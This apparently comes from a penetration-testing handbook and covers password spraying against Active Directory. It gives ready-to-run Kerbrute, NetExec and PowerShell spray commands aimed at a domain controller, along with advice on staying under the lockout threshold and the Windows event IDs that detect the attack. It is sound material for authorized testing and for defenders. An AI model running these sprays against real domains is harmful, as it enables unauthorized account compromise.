# Password Spraying

Test one common password across many domain accounts at a time—always checking the domain lockout threshold first so accounts are not locked out.

---

## Prerequisites
- Valid username list (from [Unauthenticated Recon](../../recon/unauthenticated.md) or LDAP).
- Domain password policy (`Lockout Threshold`, `Observation Window`).

{% tabs %}
{% tab title="Linux (Kerbrute / NetExec)" %}
```bash
# Kerberos spray (fast, low-noise, respects single password per run)
kerbrute passwordspray --dc <DC_IP> -d <DOMAIN> valid_users.txt 'Spring2026!'

# SMB spray via NetExec (auto-stops or skips on lockout if configured)
nxc smb <DC_IP> -u valid_users.txt -p 'Spring2026!' --continue-on-success

# User-as-password check
nxc smb <DC_IP> -u valid_users.txt -p valid_users.txt --no-bruteforce --continue-on-success
```
{% endtab %}
{% tab title="Windows (DomainPasswordSpray)" %}
```powershell
. C:\AD\Tools\DomainPasswordSpray.ps1
Invoke-DomainPasswordSpray -UserList .\valid_users.txt -Password 'Spring2026!' -OutFile sprayed.txt
```
{% endtab %}
{% endtabs %}

{% hint style="danger" %}
**Lockout Rule:** Check `Get-ADDefaultDomainPasswordPolicy` or `nxc smb <DC_IP> --pass-pol` before spraying. Never exceed `LockoutThreshold - 2` attempts within the `ObservationWindow` (typically 30 minutes).
{% endhint %}

**Detection:** Event ID `4625` (failed logon), `4771` (Kerberos pre-auth failed), `4740` (account locked out).

